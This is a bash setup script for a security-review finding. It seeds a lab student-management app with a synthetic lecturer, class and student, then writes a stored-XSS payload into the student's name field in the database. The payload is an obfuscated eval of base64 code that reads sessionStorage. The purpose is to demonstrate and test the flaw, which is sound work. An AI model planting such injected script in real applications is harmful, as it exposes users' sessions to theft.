#!/usr/bin/env bash
# F10 setup (baseline only): a synthetic lecturer NV901 with class LX02 and student SVX02.
# The DBA then writes a payload into SINHVIEN.HOTEN. The click step is done in a browser
# (see SECURITY_REVIEW.md F10). Credentials for the synthetic lecturer are written to $OUT_DIR.
#
# Required: BASE_URL, DB_CONTAINER, SA_PW_FILE, OUT_DIR
set -euo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
: "${BASE_URL:?}" "${DB_CONTAINER:?}" "${SA_PW_FILE:?}" "${OUT_DIR:?}"
mkdir -p "$OUT_DIR" && chmod 700 "$OUT_DIR"
LC() { node "$HERE/lab_crypto.mjs" "$@"; }
DBA() {
  docker exec -e SQLCMDPASSWORD="$(cat "$SA_PW_FILE")" "$DB_CONTAINER" \
    /opt/mssql-tools18/bin/sqlcmd -S localhost -U sa -C -b -d QLSVNhom -h -1 -W -Q "SET NOCOUNT ON; $1"
}
JAR="$OUT_DIR/jar"; rm -f "$JAR" "$OUT_DIR/nv001.jar"
DBA "DELETE FROM BANGDIEM WHERE MASV=N'SVX02'; DELETE FROM SINHVIEN WHERE MASV=N'SVX02'; DELETE FROM LOP WHERE MALOP=N'LX02'; DELETE FROM NHANVIEN WHERE MANV=N'NV901';" >/dev/null

LC keygen "$OUT_DIR/key"
PW="$(openssl rand -hex 12)"; printf '%s' "$PW" > "$OUT_DIR/password"; chmod 600 "$OUT_DIR/password"
curl -s -c "$OUT_DIR/nv001.jar" -H 'Content-Type: application/json' \
  -d "{\"tendn\":\"andrewCarter\",\"matkhauHash\":\"$(LC sha1-utf16le nv001pass)\"}" "$BASE_URL/api/auth/login" >/dev/null
curl -s -b "$OUT_DIR/nv001.jar" -H 'Content-Type: application/json' -d "$(jq -nc \
  --arg pub "$(cat "$OUT_DIR/key/public.pem")" --arg mk "$(LC sha1-utf16le "$PW")" --arg l "$(LC encrypt "$OUT_DIR/key/public.pem" 1)" \
  '{manv:"NV901",hoten:"Synthetic Lecturer Two",email:"nv901@example.test",luongEncrypted:$l,tendn:"xssLecturer",mkHash:$mk,pub:$pub}')" \
  "$BASE_URL/api/employees" | jq -c '{created:.success}'
curl -s -c "$JAR" -b "$JAR" -H 'Content-Type: application/json' \
  -d "{\"tendn\":\"xssLecturer\",\"matkhauHash\":\"$(LC sha1-utf16le "$PW")\"}" "$BASE_URL/api/auth/login" | jq -c '{login:.success}'
curl -s -b "$JAR" -H 'Content-Type: application/json' -d '{"malop":"LX02","tenlop":"Synthetic class two"}' "$BASE_URL/api/classes" | jq -c '{class:.success}'
curl -s -b "$JAR" -H 'Content-Type: application/json' \
  -d "{\"masv\":\"SVX02\",\"hoten\":\"Benign Name\",\"malop\":\"LX02\",\"tendn\":\"svx02\",\"matkhauHash\":\"$(LC sha1-utf16le "$(openssl rand -hex 8)")\"}" \
  "$BASE_URL/api/classes/LX02/students" | jq -c '{student:.success}'

# The DBA rewrites the student's name. Only characters left unencoded by encodeURIComponent are used.
PAYLOAD="x'-eval(atob('ZG9jdW1lbnQudGl0bGU9SlNPTi5zdHJpbmdpZnkoc2Vzc2lvblN0b3JhZ2UpLmxlbmd0aCAg'))-'"
DBA "UPDATE SINHVIEN SET HOTEN = N'$(printf '%s' "$PAYLOAD" | sed "s/'/''/g")' WHERE MASV = N'SVX02'" >/dev/null
echo "stored HOTEN: $(DBA "SELECT HOTEN FROM SINHVIEN WHERE MASV=N'SVX02'")"
